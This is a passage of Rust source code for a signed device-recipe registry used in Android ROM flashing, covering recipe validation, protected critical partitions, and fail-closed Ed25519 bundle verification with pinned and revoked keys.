#![cfg_attr(not(test), deny(clippy::unwrap_used, clippy::expect_used))]

#[cfg(all(feature = "dev-key-override", not(debug_assertions)))]
compile_error!("dev-key-override cannot be enabled in release builds (`not(debug_assertions)`)");

pub mod crypto;
pub mod pinned_keys;

#[cfg(any(test, feature = "test-signing"))]
pub use crypto::EphemeralSigningKey;
pub use crypto::{CryptoError, VerifyingKey};
use serde::{Deserialize, Serialize};
use std::collections::BTreeSet;
use std::fmt;
use thiserror::Error;

/// Schema version required for signed registry bundles.
pub const REGISTRY_BUNDLE_SCHEMA_VERSION: &str = "rompilot.registry.v1";
/// Frozen stable major schema version for GA device recipes.
pub const STABLE_REGISTRY_FORMAT_MAJOR: u64 = 1;
/// Canonical stable GA recipe format string (`v1.0 GA`).
pub const STABLE_REGISTRY_FORMAT_VERSION: &str = "1.0.0";

/// Cryptographic verification status of a loaded device recipe registry.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub enum SignatureStatus {
    Verified,
    Unverified,
}

/// Typed, non-shell actions permitted inside a device recipe (safety invariant S11).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub enum RecipeActionKind {
    UnlockGuidance,
    FlashPartition,
    RebootBootloader,
    VerifyBoot,
}

/// Hardware device family determining carrier/region checks and unlock flow.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Default, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum DeviceFamily {
    #[default]
    Pixel,
    Motorola,
    OnePlusGlobal,
    Xiaomi,
}

/// Bootloader unlock protocol required by a [`DeviceRecipe`] family.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Default, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum BootloaderUnlockMethod {
    #[default]
    FastbootFlashingUnlock,
    FastbootOemUnlock,
    MotorolaOemUnlockKey,
    XiaomiCommunityApproval,
}

/// Carrier, regional, and project-ID restrictions enforced before unlocking or flashing (S2, S10).
#[derive(Debug, Clone, PartialEq, Eq, Default, Serialize, Deserialize)]
pub struct VariantConstraints {
    #[serde(default)]
    pub blocked_carriers: Vec<String>,
    #[serde(default)]
    pub allowed_regions: Vec<String>,
    #[serde(default)]
    pub blocked_project_ids: Vec<String>,
}

fn default_experimental() -> bool {
    true
}

/// Physical hardware attestation metadata for a device recipe (`roadmap.md` §3).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct HardwareAttestation {
    #[serde(default = "default_experimental")]
    pub experimental: bool,
    #[serde(default)]
    pub hardware_attested: bool,
    #[serde(default)]
    pub tested_units: u32,
    #[serde(default)]
    pub notes: String,
}

impl Default for HardwareAttestation {
    fn default() -> Self {
        Self {
            experimental: true,
            hardware_attested: false,
            tested_units: 0,
            notes: String::new(),
        }
    }
}

/// Vendor or carrier bootloader unlock policy recorded for a device recipe.
#[derive(Debug, Clone, PartialEq, Eq, Default, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum UnlockPolicy {
    #[default]
    Allowed,
    RequiresVendorApproval {
        reason: String,
    },
    Blocked {
        reason: String,
    },
}

/// Signed ROM artifact metadata bound to a [`DeviceRecipe`].
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RomEntry {
    pub project: String,
    pub version: String,
    pub sha256: String,
    pub min_anti_rollback: Option<u64>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub archive_filename: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub archive_bytes: Option<u64>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub boot_partitions: Vec<StockPartitionImage>,
}

/// Signed stock partition image descriptor used by v0.5 Lifeline restore plans (S3, S4, S8).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct StockPartitionImage {
    pub partition: String,
    pub image_filename: String,
    pub sha256: String,
    pub bytes: u64,
    #[serde(default)]
    pub allow_critical_partition: bool,
}

/// Verified stock firmware bundle specification bound to a [`DeviceRecipe`] (S3, S4, S6, S8).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct StockRestoreSpec {
    pub version: String,
    pub min_anti_rollback: Option<u64>,
    pub archive_sha256: String,
    pub archive_bytes: u64,
    #[serde(default)]
    pub target_slot: Option<String>,
    pub partitions: Vec<StockPartitionImage>,
}

/// Curated, typed recipe describing compatible models, ROM entries, and actions.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DeviceRecipe {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub format_version: Option<String>,
    pub codename: String,
    pub models: Vec<String>,
    pub skus: Vec<String>,
    pub roms: Vec<RomEntry>,
    pub actions: Vec<RecipeActionKind>,
    #[serde(default)]
    pub unlock_policy: UnlockPolicy,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub stock_restore: Option<StockRestoreSpec>,
    #[serde(default)]
    pub family: DeviceFamily,
    #[serde(default)]
    pub unlock_method: BootloaderUnlockMethod,
    #[serde(default)]
    pub variant_constraints: VariantConstraints,
    #[serde(default)]
    pub hardware_attestation: HardwareAttestation,
}

/// Critical bootloader, radio, EFS, and dynamic partition names protected by safety invariant S8.
pub const CRITICAL_PARTITIONS_S8: &[&str] = &[
    "bootloader",
    "radio",
    "modem",
    "xbl",
    "xbl_config",
    "abl",
    "tz",
    "hyp",
    "devcfg",
    "pmic",
    "aop",
    "keymaster",
    "qupfw",
    "uefisecapp",
    "shrm",
    "cpucp",
    "featenabler",
    "imagefv",
    "multiimgoem",
    "multiimgqti",
    "frp",
    "persist",
    "devinfo",
    "modemst1",
    "modemst2",
    "fsg",
    "fsc",
    "efs",
    "nvram",
    "sbl1",
    "rpm",
    "preloader",
    "lk",
    "pvmfw",
    "super",
];

/// Returns `true` if `partition` (ignoring `_a`/`_b` slot suffix) is an S8 critical partition.
pub fn is_critical_partition_s8(partition: &str) -> bool {
    let base = partition
        .strip_suffix("_a")
        .or_else(|| partition.strip_suffix("_b"))
        .unwrap_or(partition);
    CRITICAL_PARTITIONS_S8.contains(&base)
}

/// Vendor-level bootloader unlock policy classification (`ADR 0012`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum BrandPolicyStatus {
    Allowed,
    RestrictedApproval,
    Discontinued,
    NeverSupported,
}

/// Primary-source provenance citation bound to a [`BrandUnlockPolicy`] entry.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct BrandProvenance {
    pub source_url: String,
    pub retrieved_at: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub fact: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub retrieval_note: Option<String>,
}

/// Brand-level bootloader unlock policy record (`ADR 0012`).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct BrandUnlockPolicy {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub format_version: Option<String>,
    pub brand: String,
    pub display_name: String,
    #[serde(default)]
    pub aliases: Vec<String>,
    pub status: BrandPolicyStatus,
    pub unlock_method: String,
    pub summary: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub os_scope: Option<String>,
    #[serde(default)]
    pub carrier_restrictions: Vec<String>,
    #[serde(default)]
    pub prerequisites: Vec<String>,
    #[serde(default)]
    pub notes: String,
    pub provenance: Vec<BrandProvenance>,
}

/// Outcome of a community hardware test in a [`CommunityAttestation`].
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AttestationOutcome {
    InstallSucceeded,
    RestoreSucceeded,
    BootFailed,
    InstallFailedRecovered,
}

/// Community hardware-test attestation record (`ADR 0015`, Phase H).
///
/// Unsigned review-queue data only: never part of the signed bundle, never
/// consumed by verdict/UI/export, and never sets `hardware_attested`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct CommunityAttestation {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub format_version: Option<String>,
    pub attestation_id: String,
    pub attester: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub attester_key_id: Option<String>,
    pub codename: String,
    pub model: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub sku: Option<String>,
    pub rom_project: String,
    pub rom_version: String,
    pub rom_sha256: String,
    pub outcome: AttestationOutcome,
    pub tested_units: u32,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub android_version: Option<String>,
    pub attested_at: String,
    #[serde(default)]
    pub notes: String,
    pub provenance: Vec<BrandProvenance>,
}

/// Structured lint violation emitted when checking a device recipe or brand policy.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RecipeLintViolation {
    pub code: String,
    pub field: String,
    pub message: String,
}

impl fmt::Display for RecipeLintViolation {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "[{}] {}: {}", self.code, self.field, self.message)
    }
}

fn default_bundle_version() -> u64 {
    1
}

/// Pinned production Ed25519 verifying key bound to an allowed `key_id`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PinnedVerifyingKey {
    pub key_id: String,
    pub verifying_key_hex: String,
}

/// Identity binding for a pinned Telegram Path B publisher key (Phase H publisher programme).
///
/// A pinned key alone proves only "this key signed"; a binding additionally pins *who*:
/// manifests signed by `key_id` must claim exactly `publisher_id` + `channel_handle`, and
/// (when `allowed_hosts` is non-empty) must download only from those hosts — narrowed
/// against, never instead of, the global source allowlist. Production policy requires a
/// binding for every pinned publisher key once the bindings table is non-empty.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PublisherBinding {
    pub key_id: String,
    pub publisher_id: String,
    pub channel_handle: String,
    #[serde(default)]
    pub allowed_hosts: Vec<String>,
}

/// Provenance trust tier established when verifying a [`SignedRegistryBundle`].
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum TrustTier {
    PinnedProductionKey,
    CustomKeyUnpinned,
}

/// Fail-closed verification policy enforcing pinned keys, revocation, expiry, and bundle anti-rollback (P0-2, P1-3).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RegistryTrustPolicy {
    #[serde(default)]
    pub pinned_keys: Vec<PinnedVerifyingKey>,
    #[serde(default)]
    pub revoked_key_ids: Vec<String>,
    #[serde(default = "default_bundle_version")]
    pub min_bundle_version: u64,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub min_issued_at_utc: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub current_time_utc: Option<String>,
    #[serde(default)]
    pub allow_unpinned_custom_key: bool,
}

impl Default for RegistryTrustPolicy {
    fn default() -> Self {
        Self {
            pinned_keys: Vec::new(),
            revoked_key_ids: Vec::new(),
            min_bundle_version: 1,
            min_issued_at_utc: None,
            current_time_utc: None,
            allow_unpinned_custom_key: false,
        }
    }
}

impl RegistryTrustPolicy {
    /// Constructs the fail-closed production trust policy using compiled-in pinned keys and revocations.
    pub fn production_pinned(current_time_utc: Option<String>) -> Self {
        Self {
            pinned_keys: crate::pinned_keys::production_registry_pinned_keys(),
            revoked_key_ids: crate::pinned_keys::production_registry_revoked_key_ids(),
            min_bundle_version: 1,
            min_issued_at_utc: None,
            current_time_utc,
            allow_unpinned_custom_key: false,
        }
    }
}

/// Offline-signed registry bundle verified before parsing untrusted recipe JSON.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SignedRegistryBundle {
    pub schema_version: String,
    pub key_id: String,
    pub issued_at: String,
    #[serde(default = "default_bundle_version")]
    pub bundle_version: u64,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub expires_at: Option<String>,
    pub recipes_json: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub brand_policies: Vec<BrandUnlockPolicy>,
    pub signature_hex: String,
}

/// Validation or trust errors when inspecting registry data.
#[derive(Debug, Error)]
pub enum RegistryError {
    #[error("registry signature is unverified")]
    UnverifiedSignature,
    #[error("registry signing key '{0}' is revoked or untrusted by policy")]
    UntrustedKey(String),
    #[error("registry bundle expired or rolled back: {0}")]
    ReplayOrExpired(String),
    #[error("invalid registry bundle: {0}")]
    InvalidBundle(String),
    #[error("invalid device recipe: {0}")]
    InvalidRecipe(String),
    #[error("invalid brand unlock policy: {0}")]
    InvalidBrandPolicy(String),
    #[error("invalid community attestation: {0}")]
    InvalidAttestation(String),
    #[error("unsupported registry format version '{0}' (supported stable major: 1.x.y)")]
    UnsupportedSchemaFormat(String),
}

impl BrandUnlockPolicy {
    /// Validates structural invariants, non-shell safety rules, and HTTPS + date provenance.
    pub fn validate(&self) -> Result<(), RegistryError> {
        let value = serde_json::to_value(self).map_err(|err| {
            RegistryError::InvalidBrandPolicy(format!("failed serializing brand policy: {err}"))
        })?;
        let violations = lint_brand_policy_value(&value);
        if let Some(fv) = &self.format_version {
            parse_stable_format_version(fv)?;
        }
        if !violations.is_empty() {
            let joined = violations
                .iter()
                .map(ToString::to_string)
                .collect::<Vec<_>>()
                .join("; ");
            return Err(RegistryError::InvalidBrandPolicy(joined));
        }
        Ok(())
    }

    /// Returns `true` when `candidate` matches `brand`, `display_name`, or any alias (case-insensitive).
    pub fn matches_brand(&self, candidate: &str) -> bool {
        let trimmed = candidate.trim();
        if trimmed.is_empty() {
            return false;
        }
        self.brand.eq_ignore_ascii_case(trimmed)
            || self.display_name.eq_ignore_ascii_case(trimmed)
            || self
                .aliases
                .iter()
                .any(|alias| alias.trim().eq_ignore_ascii_case(trimmed))
    }
}

impl CommunityAttestation {
    /// Validates structural invariants, non-shell safety rules (S11), `tested_units >= 1`,
    /// and structured `https://` + `YYYY-MM-DD` provenance (same lint as brand policies).
    pub fn validate(&self) -> Result<(), RegistryError> {
        let value = serde_json::to_value(self).map_err(|err| {
            RegistryError::InvalidAttestation(format!(
                "failed serializing community attestation: {err}"
            ))
        })?;
        let violations = lint_attestation_value(&value);
        if let Some(fv) = &self.format_version {
            parse_stable_format_version(fv)?;
        }
        if !violations.is_empty() {
            let joined = violations
                .iter()
                .map(ToString::to_string)
                .collect::<Vec<_>>()
                .join("; ");
            return Err(RegistryError::InvalidAttestation(joined));
        }
        Ok(())
    }
}

/// Parses and validates a standalone [`CommunityAttestation`] JSON document.
pub fn parse_community_attestation_json(raw: &str) -> Result<CommunityAttestation, RegistryError> {
    let value: serde_json::Value = serde_json::from_str(raw).map_err(|err| {
        RegistryError::InvalidAttestation(format!("invalid attestation JSON: {err}"))
    })?;
    let violations = lint_attestation_value(&value);
    let attestation: CommunityAttestation = serde_json::from_value(value).map_err(|err| {
        RegistryError::InvalidAttestation(format!("invalid community attestation schema: {err}"))
    })?;
    if let Some(fv) = &attestation.format_version {
        parse_stable_format_version(fv)?;
    }
    if !violations.is_empty() {
        let joined = violations
            .iter()
            .map(ToString::to_string)
            .collect::<Vec<_>>()
            .join("; ");
        return Err(RegistryError::InvalidAttestation(joined));
    }
    Ok(attestation)
}

/// Validates a slice of [`CommunityAttestation`] entries and rejects duplicate `attestation_id` keys.
pub fn validate_community_attestations(
    attestations: &[CommunityAttestation],
) -> Result<(), RegistryError> {
    let mut seen = BTreeSet::new();
    for attestation in attestations {
        attestation.validate()?;
        let normalized = attestation.attestation_id.trim().to_ascii_lowercase();
        if !seen.insert(normalized) {
            return Err(RegistryError::InvalidAttestation(format!(
                "duplicate community attestation '{}'",
                attestation.attestation_id
            )));
        }
    }
    Ok(())
}

impl DeviceRecipe {
    /// Validates structural invariants and stable schema format compatibility before evaluation.
    pub fn validate(&self) -> Result<(), RegistryError> {
        if let Some(fv) = &self.format_version {
            parse_stable_format_version(fv)?;
        }
        if !is_valid_codename(&self.codename) {
            return Err(RegistryError::InvalidRecipe(
                "codename must be non-empty and match [A-Za-z0-9._-]+".to_string(),
            ));
        }
        if self.actions.is_empty() {
            return Err(RegistryError::InvalidRecipe(
                "actions must contain at least one typed RecipeActionKind".to_string(),
            ));
        }
        if self.models.is_empty() || self.models.iter().any(|m| m.trim().is_empty()) {
            return Err(RegistryError::InvalidRecipe(
                "models must contain at least one non-empty entry".to_string(),
            ));
        }
        if self.skus.iter().any(|s| s.trim().is_empty()) {
            return Err(RegistryError::InvalidRecipe(
                "skus must not contain empty entries".to_string(),
            ));
        }
        for rom in &self.roms {
            if rom.project.trim().is_empty() || rom.version.trim().is_empty() {
                return Err(RegistryError::InvalidRecipe(
                    "ROM entry project and version must not be empty".to_string(),
                ));
            }
            if !is_valid_sha256_hex(&rom.sha256) {
                return Err(RegistryError::InvalidRecipe(format!(
                    "ROM entry '{}' has invalid SHA-256 hex digest",
                    rom.project
                )));
            }
            if let Some(filename) = &rom.archive_filename {
                if !is_safe_image_filename(filename) {
                    return Err(RegistryError::InvalidRecipe(format!(
                        "ROM entry '{}' has unsafe archive_filename '{filename}'",
                        rom.project
                    )));
                }
            }
            if rom.archive_bytes == Some(0) {
                return Err(RegistryError::InvalidRecipe(format!(
                    "ROM entry '{}' archive_bytes must be non-zero",
                    rom.project
                )));
            }
            if !rom.boot_partitions.is_empty() {
                validate_partition_list("rom.boot_partitions", &rom.boot_partitions)?;
            }
        }
        match &self.unlock_policy {
            UnlockPolicy::Allowed => {}
            UnlockPolicy::RequiresVendorApproval { reason } | UnlockPolicy::Blocked { reason } => {
                if reason.trim().is_empty() {
                    return Err(RegistryError::InvalidRecipe(
                        "unlock_policy reason must not be empty".to_string(),
                    ));
                }
            }
        }
        if let Some(stock) = &self.stock_restore {
            stock.validate()?;
        }
        if self
            .variant_constraints
            .blocked_carriers
            .iter()
            .any(|c| c.trim().is_empty())
            || self
                .variant_constraints
                .allowed_regions
                .iter()
                .any(|r| r.trim().is_empty())
            || self
                .variant_constraints
                .blocked_project_ids
                .iter()
                .any(|p| p.trim().is_empty())
        {
            return Err(RegistryError::InvalidRecipe(
                "variant_constraints must not contain empty entries".to_string(),
            ));
        }
        if self.hardware_attestation.hardware_attested
            && self.hardware_attestation.tested_units == 0
        {
            return Err(RegistryError::InvalidRecipe(
                "hardware_attested recipe must record tested_units >= 1".to_string(),
            ));
        }
        if !self.hardware_attestation.hardware_attested && !self.hardware_attestation.experimental {
            return Err(RegistryError::InvalidRecipe(
                "unattested recipe must remain marked experimental: true".to_string(),
            ));
        }
        Ok(())
    }
}

impl StockRestoreSpec {
    /// Validates stock firmware metadata, partition identifiers, S8 critical flags, and SHA-256 digests.
    pub fn validate(&self) -> Result<(), RegistryError> {
        if self.version.trim().is_empty() {
            return Err(RegistryError::InvalidRecipe(
                "stock_restore version must not be empty".to_string(),
            ));
        }
        if !is_valid_sha256_hex(&self.archive_sha256) {
            return Err(RegistryError::InvalidRecipe(
                "stock_restore archive_sha256 must be 64 lowercase hex chars".to_string(),
            ));
        }
        if self.archive_bytes == 0 {
            return Err(RegistryError::InvalidRecipe(
                "stock_restore archive_bytes must be non-zero".to_string(),
            ));
        }
        if let Some(slot) = &self.target_slot {
            if slot != "a" && slot != "b" {
                return Err(RegistryError::InvalidRecipe(format!(
                    "stock_restore target_slot must be 'a' or 'b', got '{slot}'"
                )));
            }
        }
        if self.partitions.is_empty() {
            return Err(RegistryError::InvalidRecipe(
                "stock_restore partitions must not be empty".to_string(),
            ));
        }

        validate_partition_list("stock_restore", &self.partitions)
    }
}

fn validate_partition_list(
    context: &str,
    partitions: &[StockPartitionImage],
) -> Result<(), RegistryError> {
    let mut seen_parts = BTreeSet::new();
    for part in partitions {
        if !is_valid_partition_ident(&part.partition) {
            return Err(RegistryError::InvalidRecipe(format!(
                "invalid {context} partition '{}'",
                part.partition
            )));
        }
        if !seen_parts.insert(part.partition.as_str()) {
            return Err(RegistryError::InvalidRecipe(format!(
                "duplicate {context} partition '{}'",
                part.partition
            )));
        }
        if !is_safe_image_filename(&part.image_filename) {
            return Err(RegistryError::InvalidRecipe(format!(
                "invalid {context} image_filename '{}'",
                part.image_filename
            )));
        }
        if !is_valid_sha256_hex(&part.sha256) {
            return Err(RegistryError::InvalidRecipe(format!(
                "{context} partition '{}' has invalid sha256",
                part.partition
            )));
        }
        if part.bytes == 0 {
            return Err(RegistryError::InvalidRecipe(format!(
                "{context} partition '{}' bytes must be non-zero",
                part.partition
            )));
        }
    }
    Ok(())
}

impl SignedRegistryBundle {
    /// Returns the unambiguously delimited domain-separated byte payload covered by `signature_hex`.
    ///
    /// Legacy bundles without `brand_policies` produce the exact 7-field v1.0.0 payload so
    /// existing signatures continue verifying identically. When `brand_policies` is non-empty,
    /// a domain-separated length-prefixed canonical JSON array is appended.
    pub fn canonical_signing_payload(&self) -> Result<Vec<u8>, RegistryError> {
        let mut payload = format!(
            "{}\n{}\n{}\n{}\n{}\n{}\n{}",
            self.schema_version,
            self.key_id,
            self.issued_at,
            self.bundle_version,
            self.expires_at.as_deref().unwrap_or(""),
            self.recipes_json.len(),
            self.recipes_json
        );
        if !self.brand_policies.is_empty() {
            let brands_json = serde_json::to_string(&self.brand_policies).map_err(|err| {
                RegistryError::InvalidBundle(format!("failed to serialize brand policies: {err}"))
            })?;
            payload.push_str(&format!(
                "\nbrand_policies\n{}\n{}",
                brands_json.len(),
                brands_json
            ));
        }
        Ok(payload.into_bytes())
    }

    /// Returns the unambiguously delimited domain-separated byte payload covered by `signature_hex`.
    pub fn signing_payload(&self) -> Vec<u8> {
        self.canonical_signing_payload().unwrap_or_default()
    }

    /// Deserializes a JSON-encoded signed registry bundle.
    pub fn from_json(bundle_json: &str) -> Result<Self, RegistryError> {
        serde_json::from_str(bundle_json)
            .map_err(|err| RegistryError::InvalidBundle(format!("invalid bundle JSON: {err}")))
    }

    /// Serializes this bundle as pretty-printed JSON.
    pub fn to_pretty_json(&self) -> Result<String, RegistryError> {
        serde_json::to_string_pretty(self).map_err(|err| {
            RegistryError::InvalidBundle(format!("failed to serialize bundle: {err}"))
        })
    }

    /// Validates `recipes`, serializes them canonically, and signs the bundle offline (`bundle_version = 1`).
    #[cfg(any(test, feature = "test-signing"))]
    pub fn sign_with(
        key_id: impl Into<String>,
        issued_at: impl Into<String>,
        recipes: &[DeviceRecipe],
        signer: &EphemeralSigningKey,
    ) -> Result<Self, RegistryError> {
        Self::sign_with_metadata(key_id, issued_at, 1, None, recipes, signer)
    }

    /// Validates `recipes`, metadata (`key_id`, RFC 3339 UTC `issued_at`/`expires_at`, `bundle_version`),
    /// and signs the bundle offline.
    #[cfg(any(test, feature = "test-signing"))]
    pub fn sign_with_metadata(
        key_id: impl Into<String>,
        issued_at: impl Into<String>,
        bundle_version: u64,
        expires_at: Option<String>,
        recipes: &[DeviceRecipe],
        signer: &EphemeralSigningKey,
    ) -> Result<Self, RegistryError> {
        Self::sign_with_metadata_and_brands(
            key_id,
            issued_at,
            bundle_version,
            expires_at,
            recipes,
            &[],
            signer,
        )
    }

    /// Validates `recipes`, `brand_policies`, and metadata (`key_id`, RFC 3339 UTC
    /// `issued_at`/`expires_at`, `bundle_version`), and signs the bundle offline.
    #[cfg(any(test, feature = "test-signing"))]
    pub fn sign_with_metadata_and_brands(
        key_id: impl Into<String>,
        issued_at: impl Into<String>,
        bundle_version: u64,
        expires_at: Option<String>,
        recipes: &[DeviceRecipe],
        brand_policies: &[BrandUnlockPolicy],
        signer: &EphemeralSigningKey,
    ) -> Result<Self, RegistryError> {
        let key_id = key_id.into();
        let issued_at = issued_at.into();
        validate_bundle_metadata(&key_id, &issued_at, bundle_version, expires_at.as_deref())?;
        validate_recipe_collection(recipes)?;
        validate_brand_policies(brand_policies)?;
        let recipes_json = serde_json::to_string(recipes).map_err(|err| {
            RegistryError::InvalidBundle(format!("failed to serialize recipes: {err}"))
        })?;

        let mut bundle = Self {
            schema_version: REGISTRY_BUNDLE_SCHEMA_VERSION.to_string(),
            key_id,
            issued_at,
            bundle_version,
            expires_at,
            recipes_json,
            brand_policies: brand_policies.to_vec(),
            signature_hex: String::new(),
        };
        let payload = bundle.canonical_signing_payload()?;
        bundle.signature_hex = signer.sign_hex(&payload);
        Ok(bundle)
    }
}

/// In-memory device recipe store that refuses lookups unless verified.
///
/// Intentionally does NOT derive `Deserialize` so untrusted JSON cannot forge `SignatureStatus::Verified`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Registry {
    signature_status: SignatureStatus,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    trust_tier: Option<TrustTier>,
    key_id: Option<String>,
    issued_at: Option<String>,
    bundle_version: Option<u64>,
    expires_at: Option<String>,
    recipes: Vec<DeviceRecipe>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    brand_policies: Vec<BrandUnlockPolicy>,
}

impl Default for Registry {
    fn default() -> Self {
        Self::empty()
    }
}

impl Registry {
    /// Creates an empty, unverified registry that fails closed on all lookups.
    pub fn empty() -> Self {
        Self {
            signature_status: SignatureStatus::Unverified,
            trust_tier: None,
            key_id: None,
            issued_at: None,
            bundle_version: None,
            expires_at: None,
            recipes: Vec::new(),
            brand_policies: Vec::new(),
        }
    }

    /// Creates a registry marked as signature-verified from pre-verified recipes (tests only).
    #[cfg(test)]
    pub fn from_verified_recipes(recipes: Vec<DeviceRecipe>) -> Self {
        Self {
            signature_status: SignatureStatus::Verified,
            trust_tier: None,
            key_id: None,
            issued_at: None,
            bundle_version: None,
            expires_at: None,
            recipes,
            brand_policies: Vec::new(),
        }
    }

    /// Verifies `bundle`'s Ed25519 signature against `verifying_key` BEFORE parsing recipes.
    ///
    /// Never downgrades to unsigned: any signature, metadata, JSON, or schema failure returns `Err`.
    #[cfg(any(test, feature = "test-signing"))]
    pub fn from_signed_bundle(
        bundle: &SignedRegistryBundle,
        verifying_key: &VerifyingKey,
    ) -> Result<Self, RegistryError> {
        Self::verify_signed_bundle_with_tier(bundle, verifying_key, None)
    }

    fn verify_signed_bundle_with_tier(
        bundle: &SignedRegistryBundle,
        verifying_key: &VerifyingKey,
        trust_tier: Option<TrustTier>,
    ) -> Result<Self, RegistryError> {
        if bundle.schema_version != REGISTRY_BUNDLE_SCHEMA_VERSION {
            return Err(RegistryError::InvalidBundle(format!(
                "unsupported schema_version '{}'",
                bundle.schema_version
            )));
        }
        validate_bundle_metadata(
            &bundle.key_id,
            &bundle.issued_at,
            bundle.bundle_version,
            bundle.expires_at.as_deref(),
        )?;

        // Verify signature on raw untrusted payload BEFORE deserializing recipes_json.
        let payload = bundle.canonical_signing_payload()?;
        verifying_key
            .verify_hex(&payload, &bundle.signature_hex)
            .map_err(|_| RegistryError::UnverifiedSignature)?;

        let recipes: Vec<DeviceRecipe> = serde_json::from_str(&bundle.recipes_json)
            .map_err(|err| RegistryError::InvalidRecipe(format!("invalid recipes JSON: {err}")))?;
        validate_recipe_collection(&recipes)?;
        validate_brand_policies(&bundle.brand_policies)?;

        Ok(Self {
            signature_status: SignatureStatus::Verified,
            trust_tier,
            key_id: Some(bundle.key_id.clone()),
            issued_at: Some(bundle.issued_at.clone()),
            bundle_version: Some(bundle.bundle_version),
            expires_at: bundle.expires_at.clone(),
            recipes,
            brand_policies: bundle.brand_policies.clone(),
        })
    }

    /// Parses and verifies a JSON-encoded [`SignedRegistryBundle`] using a hex verifying key.
    #[cfg(any(test, feature = "test-signing"))]
    pub fn from_signed_bundle_json(
        bundle_json: &str,
        verifying_key_hex: &str,
    ) -> Result<Self, RegistryError> {
        let vk = VerifyingKey::from_hex(verifying_key_hex.trim())
            .map_err(|_| RegistryError::UnverifiedSignature)?;
        let bundle = SignedRegistryBundle::from_json(bundle_json)?;
        Self::from_signed_bundle(&bundle, &vk)
    }

    /// Verifies a JSON-encoded [`SignedRegistryBundle`] under a [`RegistryTrustPolicy`],
    /// enforcing pinned keys, key revocation, RFC 3339 timestamps, and monotonic anti-rollback floors.
    pub fn from_signed_bundle_with_policy(
        bundle_json: &str,
        supplied_key_hex: Option<&str>,
        policy: &RegistryTrustPolicy,
    ) -> Result<(Self, TrustTier), RegistryError> {
        let bundle = SignedRegistryBundle::from_json(bundle_json)?;
        if bundle.schema_version != REGISTRY_BUNDLE_SCHEMA_VERSION {
            return Err(RegistryError::InvalidBundle(format!(
                "unsupported schema_version '{}'",
                bundle.schema_version
            )));
        }
        validate_bundle_metadata(
            &bundle.key_id,
            &bundle.issued_at,
            bundle.bundle_version,
            bundle.expires_at.as_deref(),
        )?;

        if policy
            .revoked_key_ids
            .iter()
            .any(|rev| rev == &bundle.key_id)
        {
            return Err(RegistryError::UntrustedKey(bundle.key_id));
        }

        let (vk, trust_tier) = if let Some(pinned) = policy
            .pinned_keys
            .iter()
            .find(|pk| pk.key_id == bundle.key_id)
        {
            let pinned_vk = VerifyingKey::from_hex(pinned.verifying_key_hex.trim())
                .map_err(|_| RegistryError::UntrustedKey(bundle.key_id.clone()))?;
            if let Some(supplied) = supplied_key_hex {
                let supplied_vk = VerifyingKey::from_hex(supplied.trim())
                    .map_err(|_| RegistryError::UnverifiedSignature)?;
                if supplied_vk != pinned_vk {
                    return Err(RegistryError::UnverifiedSignature);
                }
            }
            (pinned_vk, TrustTier::PinnedProductionKey)
        } else if cfg!(any(test, feature = "dev-key-override")) && policy.allow_unpinned_custom_key
        {
            let key_hex = supplied_key_hex.ok_or(RegistryError::UnverifiedSignature)?;
            let custom_vk = VerifyingKey::from_hex(key_hex.trim())
                .map_err(|_| RegistryError::UnverifiedSignature)?;
            (custom_vk, TrustTier::CustomKeyUnpinned)
        } else {
            return Err(RegistryError::UntrustedKey(bundle.key_id));
        };

        if bundle.bundle_version < policy.min_bundle_version {
